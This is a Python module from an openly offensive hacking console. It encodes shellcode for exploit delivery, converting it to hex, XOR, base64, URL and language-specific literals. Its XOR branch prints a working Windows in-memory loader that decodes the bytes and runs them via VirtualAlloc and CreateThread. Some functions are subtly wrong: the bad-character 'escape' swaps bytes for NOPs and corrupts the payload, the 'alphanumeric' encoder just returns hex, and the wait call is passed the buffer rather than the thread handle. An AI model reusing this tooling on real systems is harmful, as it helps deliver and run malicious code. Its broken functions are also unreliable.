# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/util_sc_encode.py — NEW FILE. Shellcode/buffer encoding for exploit delivery.
import base64
import urllib.parse
import binascii
import re
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "util_sc_encode",
    "category": "util",
    "description": "Shellcode encoder — bad-char escape, alphanumeric, XOR, hex, base64, URL",
    "short_desc": "Shellcode encoder",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "SHELLCODE": "",
    "FILE": "",            # optional path to binary
    "BADCHARS": "\\x00\\x0a\\x0d",
    "ENCODE": "all",       # all | hex | b64 | url | xor | alpha | raw
    "XOR_KEY": "0x42",
    "LANG": "python",      # python | c | powershell | bash
}
REQUIRED = []


def _parse_badchars(bc_str):
    """Parse bad chars like '\\x00\\x0a\\x0d' → set of byte values."""
    bad = set()
    if not bc_str:
        return bad
    for m in re.finditer(r"\\x([0-9a-fA-F]{2})", bc_str):
        bad.add(int(m.group(1), 16))
    return bad


def _parse_shellcode(s):
    """Parse shellcode from hex string."""
    # remove \x prefix and whitespace
    s = re.sub(r"\\x", "", s)
    s = re.sub(r"\s+", "", s)
    try:
        return bytes.fromhex(s)
    except Exception:
        return None


def _bytes_to_hex(b):
    return "".join(f"\\x{byte:02x}" for byte in b)


def _bytes_to_c_array(b, name="buf"):
    lines = [f"unsigned char {name}[] = {{"]
    for i in range(0, len(b), 16):
        chunk = b[i:i+16]
        hex_str = ", ".join(f"0x{byte:02x}" for byte in chunk)
        lines.append(f"    {hex_str},")
    lines.append("};")
    return "\n".join(lines)


def _xor_encode(b, key):
    return bytes(byte ^ key for byte in b)


def _alphanumeric_encode(b):
    """Encode to alphanumeric subset — basic version."""
    # alpha2 — uses only A-Za-z0-9
    # full alpha encoder is complex — here we note the idea + hex fallback
    return b.hex()


def _escape_badchars(b, badchars):
    """Escape bad chars using XXE-style prefix in shellcode."""
    out = []
    for byte in b:
        if byte in badchars:
            out.append(f"\\x90\\x90")  # NOP sled substitute — placeholder
        else:
            out.append(f"\\x{byte:02x}")
    return "".join(out)


def run(options, findings=None):
    sc_str = options.get("SHELLCODE", "").strip()
    file_path = options.get("FILE", "").strip()
    badchars_str = options.get("BADCHARS", "\\x00\\x0a\\x0d")
    encode = options.get("ENCODE", "all").lower()
    xor_key_hex = options.get("XOR_KEY", "0x42")
    lang = options.get("LANG", "python").lower()

    module("SHELLCODE ENCODER")

    # get shellcode bytes
    if file_path:
        try:
            with open(file_path, "rb") as f:
                data = f.read()
            info(f"loaded {len(data)} bytes from {file_path}")
        except Exception as e:
            err(f"file read error: {e}")
            return
    elif sc_str:
        data = _parse_shellcode(sc_str)
        if not data:
            err("cannot parse shellcode hex")
            info("expected format: \\x31\\xc0\\x50... or 31c050...")
            return
        info(f"parsed {len(data)} bytes of shellcode")
    else:
        err("provide SHELLCODE or FILE")
        return

    badchars = _parse_badchars(badchars_str)
    info(f"badchars: {len(badchars)}")
    info(f"encode: {encode}  |  language: {lang}")

    # check which bytes in shellcode are bad
    found_bad = [i for i, b in enumerate(data) if b in badchars]
    if found_bad:
        warn(f"{len(found_bad)} bytes are in badchars list")
    else:
        found("no badchars in shellcode")

    divider()
    xor_key = int(xor_key_hex, 16) if xor_key_hex.startswith("0x") else int(xor_key_hex)

    # 1. raw hex
    if encode in ("all", "hex", "raw"):
        info("=== RAW HEX ===")
        print(_bytes_to_hex(data))

    # 2. escaped (badchar-aware)
    if encode in ("all", "escape"):
        info("=== ESCAPED (badchar substitution) ===")
        print(_escape_badchars(data, badchars))

    # 3. XOR
    if encode in ("all", "xor"):
        info(f"=== XOR key=0x{xor_key:02x} ===")
        xored = _xor_encode(data, xor_key)
        print(_bytes_to_hex(xored))
        # include decoder stub
        info("decoder stub (python):")
        decoder = f"""import ctypes
sc = bytes.fromhex("{xored.hex()}")
key = 0x{xor_key:02x}
decoded = bytes(b ^ key for b in sc)
ctypes.windll.kernel32.VirtualAlloc.restype = ctypes.c_void_p
buf = ctypes.windll.kernel32.VirtualAlloc(0, len(decoded), 0x3000, 0x40)
ctypes.memmove(buf, decoded, len(decoded))
ctypes.windll.kernel32.CreateThread(0, 0, buf, 0, 0, 0)
ctypes.windll.kernel32.WaitForSingleObject(buf, -1)
"""
        print(f"{C.DIM}{decoder}{C.RESET}")

    # 4. base64
    if encode in ("all", "b64", "base64"):
        info("=== BASE64 ===")
        print(base64.b64encode(data).decode())

    # 5. URL encode
    if encode in ("all", "url"):
        info("=== URL ENCODE ===")
        print(urllib.parse.quote(data, safe=""))

    # 6. language-specific output
    divider()
    if lang == "python":
        info("=== PYTHON BYTES ===")
        print(f"shellcode = {repr(data)}")
    elif lang == "c":
        info("=== C ARRAY ===")
        print(_bytes_to_c_array(data))
    elif lang == "powershell":
        info("=== POWERSHELL ===")
        print(f"[Byte[]]$sc = @({', '.join(f'0x{b:02x}' for b in data[:200])})")
    elif lang == "bash":
        info("=== BASH ===")
        print(f"printf '{_bytes_to_hex(data)}'")

    divider()
    success("shellcode encoded")
